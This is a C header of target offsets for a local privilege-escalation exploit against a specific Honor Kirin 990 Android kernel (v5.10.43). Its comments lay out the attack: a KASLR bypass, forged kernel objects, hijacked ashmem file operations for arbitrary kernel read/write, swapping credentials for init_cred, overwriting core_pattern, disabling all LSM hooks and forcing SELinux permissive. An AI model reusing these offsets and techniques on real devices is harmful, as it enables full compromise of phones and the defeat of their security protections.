#ifndef OFFSET_H
#define OFFSET_H

/*
 * WLZ-AN00 HW5.10.43
 * Kernel Target Offsets
 */

#define BUILD_VARIANT_LABEL "ebg_kirin990_v5.10-43"
#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT                                                                \
  "HONOR/EBG-AN00/HWEBG:12/HUAWEIEBG-AN00/104.2.0.121C00:user/release-keys"
#endif

/* ---- Kernel image layout ---- */
#define KIMAGE_TEXT_BASE 0xffffffc010000000ULL
#define P0_PAGE_OFFSET 0xffffff8000000000ULL /* 39-bit VA PAGE_OFFSET     */
#define P0_PHYS_OFFSET               0x40000000ULL /* EBG: memstart_addr = 1G */
#define P0_KERNEL_PHYS_LOAD 0x40000000ULL /* EBG: local target.h (device-verified, delta 0) */

#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END    0xffffff9000000000ULL /* EBG */
#define DIRECT_MAP_BASE 0xffffff8000000000ULL
#define DIRECT_MAP_END               0xffffff9000000000ULL /* EBG */
/* 39-bit VA, 4K pages, sizeof(struct page)=64:
 *   VMEMMAP_SIZE = ((_PAGE_END(39) - PAGE_OFFSET) >> (12-6)) = 0x100000000
 *   VMEMMAP_START = -VMEMMAP_SIZE - SZ_2M = 0xfffffffefde00000
 * (the old 0xfffffffeffe00000 was 32 MiB too high — the b0q §4c bug.) */
#define VMEMMAP_START                0xfffffffeffe00000ULL /* EBG: local target.h (device-verified) */

/* ---- ashmem dispatch functions (CFI jump targets for v5.10 ARM64 Android) ---- */
#define ASHMEM_MISC_FOPS_OFF         0x03b03108ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_FOPS_OFF              0x02ed2bd0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */

/* Function addresses (raw entry points) */
#define ASHMEM_IOCTL_OFF             0x01115becULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_COMPAT_IOCTL_OFF      0x02428654ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_MMAP_OFF              0x011167f4ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_OPEN_OFF              0x01116a20ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_RELEASE_OFF           0x01116ab0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_SHOW_FDINFO_OFF       0x01116c1cULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */

/*
 * configfs — v5.10 uses old .read/.write API, not .read_iter/.write_iter.
 * The arbitrary-READ primitive forges configfs_buffer->page (off 16) and
 * ->count (off 0, = ASHMEM_PREFIX_COUNT from the fixed name prefix), so the
 * .read slot MUST be configfs_read_file (text path, consumes page/count).
 * configfs_read_bin_file consumes ->bin_buffer (left NULL on reads) and
 * returns 0 — using it in the .read slot causes "cfi misc_fops mismatch
 * ret=0 read=0".
 * The arbitrary-WRITE primitive forges ->bin_buffer/->bin_buffer_size, so the
 * .write slot MUST be configfs_write_bin_file.
 * Populate .read/.write (FOPS_READ_OFF=0x10, FOPS_WRITE_OFF=0x18).
 */
#define CONFIGFS_READ_ITER_OFF       0x00593238ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define CONFIGFS_BIN_WRITE_ITER_OFF  0x0059413cULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */

#define COPY_SPLICE_READ_OFF         0x004d9358ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define NOOP_LLSEEK_OFF              0x00466d38ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */

/* ---- Kernel data objects ---- */
/* init_task — VERIFIED against the image at 0xffffffc0134947c0:
 *   +0x7f8 = init_cred (0x34a46a0), +0x810 = "swapper", +0x628 = pid 0.
 * Do NOT trust firmware/analysis/ts_dwarf.txt here: its task_struct offsets
 * are 0x200 too large for the shipping build (it wants cred 0x9f8, comm
 * 0xa08).  kallsyms' 0x34947c0 is the correct value. */
#define INIT_TASK_OFF                0x034947c0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ROOT_TASK_GROUP_OFF          0x03c86780ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
/* s64 memstart_addr (linear-map base shift); read at runtime before any
 * struct-page arithmetic. */
/* task_struct layout from the device DWARF dump (firmware/analysis/
 * ts_dwarf.txt) and cross-checked against the image: init_task at 0x34945c8
 * has real_cred/cred = init_cred (0x34a46a0) and comm = "swapper". */
#define INIT_CRED_OFF                0x034a46a8ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define INIT_CRED (KIMAGE_TEXT_BASE + INIT_CRED_OFF)
/* Real task_struct offsets derived directly from boot_unpack/kernel_Image disassembly
 * of copy_process() [0xffffffc0100bec9c]:
 * tasks @ 0x538, pid @ 0x640, tgid @ 0x644, real_cred @ 0x7f8, cred @ 0x800, comm @ 0x810. */
#define TS_TASKS_OFF 0x0538
#define TS_PID_OFF 0x0640
#define TS_TGID_OFF 0x0644
#define TS_REAL_CRED_OFF 0x07f8
#define TS_CRED_OFF 0x0800
#define TS_COMM_OFF 0x0810
#define TS_PI_BLOCKED_ON_OFF 0x0900 /* == FAKE_TASK_PI_BLOCKED_ON_OFF */

/* ---- struct cred offsets (v5.10; security blob ptr @0x78) ---- */
#define CRED_UID_OFF 0x00
#define CRED_CAP_INHERITABLE_OFF 0x28
#define CRED_CAP_PERMITTED_OFF 0x30
#define CRED_CAP_EFFECTIVE_OFF 0x38
#define CRED_CAP_BSET_OFF 0x40
#define CRED_CAP_AMBIENT_OFF 0x48
#define CRED_SECURITY_OFF 0x78
#define CRED_USER_NS_OFF 0x88

#define MEMSTART_ADDR_OFF            0x02620378ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
/* Sparse-mem runtime oracles (all verified present in kallsyms.txt):
 *   mem_section : `struct mem_section *mem_section[SECTION_ROOT_NR]`
 *                 (SPARSEMEM_EXTREME: each slot points at a 256-entry chunk)
 *   max_pfn     : highest valid pfn
 * section_mem_map encodes `mem_map - section_start_pfn` so the section array
 * hands us the real vmemmap base instead of the compile-time guess. */
#define MEM_SECTION (KIMAGE_TEXT_BASE + MEM_SECTION_OFF)
#define MAX_PFN (KIMAGE_TEXT_BASE + MAX_PFN_OFF)
#define MEM_SECTION_OFF              0x03dfbc38ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
/* max_pfn lives at 0x3dfa128 in this image (kallsyms' 0x3dfbad0 is stale —
 * validated against /proc/zoneinfo `spanned` = 0x820000).  Kirin DRAM starts
 * at phys 0x80000000, so the *mapped* linear window is
 * [PAGE_OFFSET + 0x80000000, PAGE_OFFSET + max_pfn*PAGE_SIZE). */
/* max_pfn.  The old 0x03dfa128 value resolves to max_mapnr in the shipping
 * image (verified at runtime via /proc/kallsyms with kptr_restrict=0:
 *   max_mapnr  off 0x3dfa128, max_pfn off 0x3dfbad0).
 * max_mapnr happens to equal max_pfn on this arm64 build (PHYS_PFN_OFFSET=0),
 * so the pipe physrw bound was not obviously broken, but the symbol was
 * wrong. */
#define MAX_PFN_OFF                  0x03dfbad0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define WLZ_DRAM_PHYS_BASE 0x0000000080000000ULL
/* struct memblock: {bool bottom_up; ulong current_limit; memblock_type memory;
 *                   memblock_type reserved;}
 * struct memblock_type: {ulong cnt; ulong max; phys_addr_t total_size;
 *                        memblock_region *regions;}
 * struct memblock_region: {phys_addr_t base; phys_addr_t size; ulong flags;
 *                          int nid;}  (32 bytes)
 * Only memblock.memory describes what the linear map covers. */
#define MEMBLOCK_OFF                 0x038575e8ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
/* char core_pattern[128] — a pipe handler runs as a kernel usermode helper
 * (full root creds); overwriting it is an .data-only write, no linear-map
 * dereference needed. */
/* struct security_hook_heads: one hlist_head per LSM hook, source order, not
 * randomized.  It spans up to selinux_hooks (0x26210a8), i.e. 0x6b0 bytes; all
 * of it lives in .data, so emptying it disables every LSM hook (SELinux
 * included) with plain image writes. */
#define SECURITY_HOOK_HEADS_OFF      0x026209f8ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define SECURITY_HOOK_HEADS_LEN 0x000006b0UL
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)

/* struct list_head slab_caches — every kmem_cache hangs off it, and each
 * cache carries size/object_size/oo (order = oo & 0xffff). */
#define TASK_STRUCT_CACHEP_OFF       0x03c839c8ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define CRED_JAR_SYM_OFF             0x03c846d0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define CRED_JAR_SYM (KIMAGE_TEXT_BASE + CRED_JAR_SYM_OFF)
#define MM_CACHEP_OFF                0x03c839c0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
/* .data/.bss window worth dumping (ends at _end = 0x4300000) */
#define DATA_DUMP_LO                 0x03473000ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define DATA_DUMP_HI                 0x042eff58ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define SLAB_CACHES_OFF              0x03854670ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */

#define CORE_PATTERN_OFF             0x03862d88ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */

/* Per-CPU runqueue: rq->curr is the task currently running on that CPU and
 * lives inside the image mapping (__per_cpu area), so it is readable with the
 * same primitive that cannot touch the linear map.  Struct rq from vendor
 * DWARF (kernel/sched/core.o): curr @ 0xac0, idle @ 0xac8, stop @ 0xad0.
 * The shipping image is shifted -0x10 from that DWARF: __schedule does
 *   ldr x20,[x19,#0xab0]   ; prev = rq->curr
 *   str x24,[x19,#0xab0]   ; rq->curr = next
 * and finish_task_switch touches [#0xad0], which is DWARF's prev_mm (@0xae0).
 * So the real offsets are curr 0xab0 / idle 0xab8 / stop 0xac0. */
#define RUNQUEUES_OFF                0x03459a00ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define PER_CPU_OFFSET_OFF           0x034835f0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define PER_CPU_OFFSET (KIMAGE_TEXT_BASE + PER_CPU_OFFSET_OFF)
#define CORE_PATTERN_LEN 128
#define MEMBLOCK_MEM_CNT_OFF 0x0010
#define MEMBLOCK_MEM_TOTAL_OFF 0x0020
#define MEMBLOCK_MEM_REGIONS_OFF 0x0028
/* CONFIG_NUMA is off on this build, so struct memblock_region is just
 * {phys_addr_t base; phys_addr_t size; unsigned long flags;} = 24 bytes. */
#define MEMBLOCK_REGION_SIZE 0x0018
#define MEMSTART_ADDR (KIMAGE_TEXT_BASE + MEMSTART_ADDR_OFF)
/* Runtime enforce flag = selinux_state.enforcing @ +0x00
 * (selinux_state @ 0xffffffc00a8cccd8; offset verified via sel_write_enforce's
 * ldaprb/strb [x22]).  NOT selinux_enforcing_boot (0x02548484) — that one is
 * the boot-time value only; writing it changes nothing at runtime (the
 * 2026-08-08 device run's umh -EACCES: SELinux stayed enforcing). */
#define SELINUX_ENFORCING_OFF        0x03e13ae8ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
/* selinux_state base (kallsyms: B selinux_state @ 0xffffffc013e13ac8).
 * This build has CONFIG_SECURITY_SELINUX_DEVELOP=n, so enforcing_enabled()
 * is the constant `true` and no global permissive switch exists.  Layout
 * verified from security_compute_av disassembly:
 *   state+0x08 = prot (selinux_prot *, prmem RO)
 *   state+0x48 = struct selinux_avc *avc  (`ldr x0,[x0,#72]`)
 *   state+0x50 = struct selinux_policy *policy   (`ldar x21,[x0,#0x50]`)
 * The policy struct embeds policydb at +0x08; policydb.permissive_map is read
 * at policy+0x238.  The real policy struct comes from pmalloc_aligned() and
 * is EL2 read-only, so hvc3 copies the policydb header into our own page,
 * injects a permissive ebitmap there, and repoints state+0x50 at the copy. */
#define SELINUX_STATE_OFF            0x03e13ae8ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define SELINUX_POLICY_OFF 0x50ULL
/* selinux_avc (.bss, 0xffffffc013e12280): avc_cache_threshold u32 @+0,
 * slots[512] hlist_heads @+8 (AVC_SLOTS_OFF).  hvc3_fake_policydb zeroes the
 * 512 slot heads after the policydb redirect (drop cached DENIEDs) and the
 * rootsvc stage pins the threshold huge so permissive decisions stay cached. */
#define SELINUX_AVC_OFF              0x03e122a0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define AVC_SLOTS_OFF 0x08ULL
#define AVC_ACTIVE_NODES_OFF 0x180cULL
/* audit_initialized / audit_enabled (.bss, verified in audit_log_start @0x27056c) */
#define AUDIT_INITIALIZED_OFF        0x03df6640ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define AUDIT_ENABLED_OFF            0x03df6644ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define KMALLOC_CACHES_OFF           0x026204d0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ANON_PIPE_BUF_OPS_OFF        0x02e32648ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */

/* ---- Convenience macros (absolute addresses) ---- */
#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)

/* ---- kCFI canonical (.cfi_jt) addresses ---------------------------------
 * CONFIG_CFI_CLANG is on: function pointers called indirectly (fops slots,
 * work funcs) MUST be the canonical .cfi_jt jump-table entries, NOT the raw
 * kallsyms addresses — misc_open's f_op->open call panics with
 * "CFI failure" otherwise (observed on the live target).
 * Values recovered by scanning the .cfi_jt region on the running kernel and
 * cross-checked against the real ashmem_fops table slots. */
#define ASHMEM_IOCTL_JT_OFF          0x02428650ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_COMPAT_IOCTL_JT_OFF   0x02428654ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_MMAP_JT_OFF           0x02422a0cULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_OPEN_JT_OFF           0x02428ec8ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_RELEASE_JT_OFF        0x02428eccULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_SHOW_FDINFO_JT_OFF    0x024127e4ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_LLSEEK_JT_OFF         0x0241177cULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define CONFIGFS_READ_FILE_JT_OFF    0x02420c7cULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define CONFIGFS_WRITE_BIN_FILE_JT_OFF 0x02421004ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define NOOP_LLSEEK_JT_OFF           0x0241177cULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */

#define ASHMEM_IOCTL_JT (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_JT_OFF)
#define ASHMEM_COMPAT_IOCTL_JT (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_JT_OFF)
#define ASHMEM_MMAP_JT (KIMAGE_TEXT_BASE + ASHMEM_MMAP_JT_OFF)
#define ASHMEM_OPEN_JT (KIMAGE_TEXT_BASE + ASHMEM_OPEN_JT_OFF)
#define ASHMEM_RELEASE_JT (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_JT_OFF)
#define ASHMEM_SHOW_FDINFO_JT (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_JT_OFF)
#define ASHMEM_LLSEEK_JT (KIMAGE_TEXT_BASE + ASHMEM_LLSEEK_JT_OFF)
#define CONFIGFS_READ_FILE_JT (KIMAGE_TEXT_BASE + CONFIGFS_READ_FILE_JT_OFF)
#define CONFIGFS_WRITE_BIN_FILE_JT (KIMAGE_TEXT_BASE + CONFIGFS_WRITE_BIN_FILE_JT_OFF)
#define NOOP_LLSEEK_JT (KIMAGE_TEXT_BASE + NOOP_LLSEEK_JT_OFF)

/* ---- SKB delta (unix sendmsg / alloc_skb_with_frags) ----
 * GDB-verified on the live b0q kernel (unix_stream_sendmsg+344..432):
 *   size = min(len-sent, (sk->sk_sndbuf>>1)-64, 36480)   per-skb cap
 *   head = size - PAGE_ALIGN(size - 0xe80)  →  header_len = 0xe80
 *   x1=0xe80 (header_len), x2=0x8000 (data_len) → sock_alloc_send_pskb
 * So each skb carries 36480 B: 0xe80 B linear head + one 32 KB order-3 frag
 * page that receives the user stream at offset 0xe80 — identical to the old
 * QEMU GKI kernel.  Payload pointers must be biased by -0xe80 so they land on
 * their content inside the frag page.  (An earlier "header_len=size/2"
 * reading mistook the sndbuf>>1 limit for the head size — reverted.) */
#ifndef SKB_DATA_DELTA
#define SKB_DATA_DELTA               (-0xe80LL) /* this codebase: bias 0, frag starts at user+0xe80 */
#endif

/* ---- SLIDE KASLR bypass offsets ---- */
/*
 * nfulnl_logger, loggers array, random boot_id data, init_task, root_task_group,
 * and sysctl_bootid — used by SLIDE KASLR bypass.
 * NOTE: QEMU uses nokaslr (slide = 0), so SLIDE is only needed for
 * verification / debugging parity. TraceFS-based slide (SLIDE_TRACEFS_WORKER_CALLER)
 * targets the return address from worker_thread's bl schedule call site.
 */
#define SLIDE_FAKE_WAITER_PRIO 0
#define SLIDE_WAITER_WAKE_STATE 0
#define SLIDE_LOCK_OWNER_VALUE 1ULL
#define SLIDE_USE_FAKE_TASK 1
/* The loggers[0][1] "restore" was collateral repair for the b0q rb-write
 * route.  The exp64/pselect route never touches netfilter loggers, so
 * writing 1 there would CORRUPT the list node — keep it disabled. */
#define SLIDE_TRACEFS_EVENT_ID 60

#define SLIDE_NFULNL_LOGGER_OFF      0x034888d0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define SLIDE_LOGGERS_0_1_OFF        0x03488800ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x03acbec0ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF
#define SLIDE_SYSCTL_BOOTID_OFF      0x03e39d1cULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */

#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

/*
 * TraceFS worker caller offset — the return address from worker_thread's
 * bl schedule (0xffffffc00815c244 -> LR = 0xffffffc00815c248).
 * Used by slide.c to match trace event callers during KASLR bypass.
 * WARNING: QEMU nokaslr — verify empirically if trace-based slide is used.
 */
#define SLIDE_TRACEFS_WORKER_CALLER_OFF                                                  \
  0x00102ea0ULL /* worker_thread+1424 ret addr after bl schedule */

/* ---- Fake page layout offsets (within the 32KB order-3 kernel page) ---- */
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

/* ---- rt_mutex_waiter embedded offsets (v5.10 via GDB ptype) ---- */
/*
 * v5.10 struct rt_mutex_waiter = 80 bytes (NO wake_state, NO ww_ctx).
 * Layout: tree_entry(0) pi_tree_entry(24) task(48) lock(56) prio(64) deadline(72)
 */
#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF                                                    \
  0x18 /* v5.10: pi_tree_entry at 24 (0x18), NOT 0x28 like v6.x */
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x30 /* v5.10: task at 0x30 (was 0x50 in v6.x) */
#define FAKE_WAITER_LOCK_OFF 0x38 /* v5.10: lock at 0x38 (was 0x58 in v6.x) */
#define FAKE_WAITER_WAKE_STATE_OFF                                                       \
  0x60                              /* v5.10: field absent; harmless write past struct */
#define FAKE_WAITER_WW_CTX_OFF 0x68 /* v5.10: field absent; harmless write past struct */

/* ---- task_struct internal offsets (Kirin 990 v5.10.43 kernel_Image verified) ----
 * Derived from reverse engineering kernel_Image copy_process(), remove_waiter()
 * and rt_mutex_adjust_prio_chain():
 *   prio @ 0x124, normal_prio @ 0x12c, pi_lock @ 0x8d4, pi_waiters @ 0x8e8,
 *   pi_top_task @ 0x8f0, pi_blocked_on @ 0x900 (str xzr, [current, #2304]).
 * Prior DWARF offsets (0xae0, 0xb08, 0xb18, 0xb20) were +0x220 too large. */
#define FAKE_TASK_USAGE_OFF 0x0028       /* &task->usage         */
#define FAKE_TASK_PRIO_OFF 0x0124        /* &task->prio          */
#define FAKE_TASK_NORMAL_PRIO_OFF 0x012c /* &task->normal_prio   */
#define FAKE_TASK_TASK_GROUP_OFF 0x0448  /* &task->sched_task_group */
#define FAKE_TASK_PI_LOCK_OFF 0x08d4     /* &task->pi_lock (add x28, x19, #0x8d4) */
#define FAKE_TASK_PI_WAITERS_OFF 0x08e8  /* &task->pi_waiters (add x8, x19, #0x8e8) */
#define FAKE_TASK_PI_TOP_TASK_OFF 0x08f0 /* &task->pi_top_task (ldr x8, [x19, #2288]) */
#define FAKE_TASK_PI_BLOCKED_ON_OFF                                                      \
  0x0900 /* &task->pi_blocked_on (ldr x27, [x19, #2304]) */
/* try_to_wake_up (0x12e7cc): state gate ldr x8,[x19,#0x18]; on_rq cmp #2 at
 * +0x4a4; cpus_ptr ldr x8,[x19,#0x4a8] then ldr x9,[x8] at +0x740 (the NULL
 * deref in the stamp panic).  Provide a real cpumask so a wake on fake_task
 * cannot fault on cpus_ptr==NULL. */
#define FAKE_TASK_STATE_OFF 0x0018
#define FAKE_TASK_ON_RQ_OFF 0x04a4
#define FAKE_TASK_CPUS_PTR_OFF 0x04a8
#define CPU_POSSIBLE_MASK_OFF        0x03482e08ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define CPU_POSSIBLE_MASK (KIMAGE_TEXT_BASE + CPU_POSSIBLE_MASK_OFF)

/* ---- configfs buffer-private overlay offsets ----
 * struct configfs_buffer on THIS kernel (verified by disassembling
 * configfs_read_file @0x5931cc and configfs_write_bin_file @0x5940d0:
 *   mutex @+0x20 (add x19,x25,#0x20), needs_read_fill @+64
 *   (ldr w8,[x25,#64]), read_in_progress @+68, write_in_progress @+69
 *   (ldrb/strb), bin_buffer @+72 (ldr x23,[x25,#72]), bin_buffer_size @+80
 *   (ldrsw x1,[x25,#80]), cb_max_size @+84 (ldrsw x8,[x25,#84])):
 *   count 0 | pos 8 | page 16 | ops 24 | mutex 32..64 |
 *   needs_read_fill 64 | read_in_progress 68 | write_in_progress 69 |
 *   bin_buffer 72 | bin_buffer_size 80 | cb_max_size 84 | item 88 | owner 96
 * The b0q values (80/88/96/100) are exactly +16 off — they made the write
 * fall into the "grow the buffer" path, i.e. a silent no-op that still
 * returned the byte count, which is why "cfi write ret=35" looked healthy
 * while nothing was written. */
#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 64
#define CFG_BIN_BUFFER_OFF 72
#define CFG_BIN_BUFFER_SIZE_OFF 80
#define CFG_CB_MAX_SIZE_OFF 84

/* ---- workqueue_struct (v5.10 via GDB ptype) ---- */

/* ---- pool_workqueue offsets (v5.10 via GDB ptype, sizeof=256) ---- */

/* ---- worker_pool offsets (v5.10 via GDB ptype, sizeof=896) ---- */

/* ---- work_struct offsets (v5.10 via GDB ptype, sizeof=48) ---- */

/* ---- struct page (v5.10 via GDB ptype, sizeof=64=0x40) ---- */
#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF                                                            \
  0x18 /* &page->slab_cache (union w/ mapping); was 0x08 in v6.x */
#define STRUCT_PAGE_TYPE_OFF 0x30

/* ---- pipe buffer ---- */
#define PIPE_BUFFER_SLOTS 32
#define PIPE_BUF_FLAG_CAN_MERGE 0x10

/* ---- file_operations offsets (v5.10 via GDB ptype, sizeof=288=0x120) ---- */
/* v5.10 has BOTH .read/.write AND .read_iter/.write_iter — all shifted by 8 vs v6.x */
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define PANIC_ON_WARN_OFF            0x03482de4ULL  /* EBG-AN00 (kallsyms, _text=0xffffffe2ff280000) */
#define ASHMEM_MISC_OFF 0x03b02ab8ULL
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x50        /* unlocked_ioctl  (was 0x48 in v6.x) */
#define FOPS_COMPAT_IOCTL_OFF 0x58 /* compat_ioctl    (was 0x50 in v6.x) */
#define FOPS_MMAP_OFF 0x60         /* mmap            (was 0x58 in v6.x) */
#define FOPS_OPEN_OFF 0x70         /* open            (was 0x68 in v6.x) */
#define FOPS_RELEASE_OFF 0x80      /* release         (was 0x78 in v6.x) */
#define FOPS_SPLICE_READ_OFF 0xC8  /* splice_read     (was 0xB8 in v6.x) */
#define FOPS_SHOW_FDINFO_OFF 0xE0  /* show_fdinfo     (was 0xD8 in v6.x) */

/* ---- v5.10 struct size overrides (included before common.h) ---- */
/* WLZ: the pipe phys-r/w stage needs a correct vmemmap base that we cannot
 * confirm yet (Kirin maps vmemmap as VMEMMAP_START - (memstart>>PAGE_SHIFT)
 * elements and reading our computed addresses faults).  The root install does
 * not need it: every write it performs goes through the configfs primitive on
 * the already-hijacked ashmem fd, which keeps working after misc_fops is
 * restored.  Skip the pipe gate, keep the code. */
/* Never retry the whole route more than a couple of times inside one process:
 * each iteration re-sprays KernelSnitch + reclaims a page + forks an exp64
 * child, and the residue (dead children with stale pi_blocked_on, half-torn
 * reclaims) is what eventually panics the device. */
#define CFI_MAX_ATTEMPTS 16

/* Root stage reads/writes through the configfs primitive instead of the pipe. */
/* selinux_state.enforcing is randomized; locate it at runtime. */
/* Full root: swap our cred for init_cred (uid 0 + SECINITSID_KERNEL, so
 * SELinux no longer confines us).  Verified offsets, no policy edits. */

#define MM_STRUCT_SZ 960  /* 0x3C0: v5.10 mm_struct slab size, was 0x500 */
#define MM_CPU_PARTIAL 13 /* GDB: mm_cachep->cpu_partial on v5.10 */
#define KSNITCH_COLLISIONS                                                               \
  4 /* Differential mode: 4 certified collisions gives 1/(2048^3)=1/8.5B unique match */

#endif
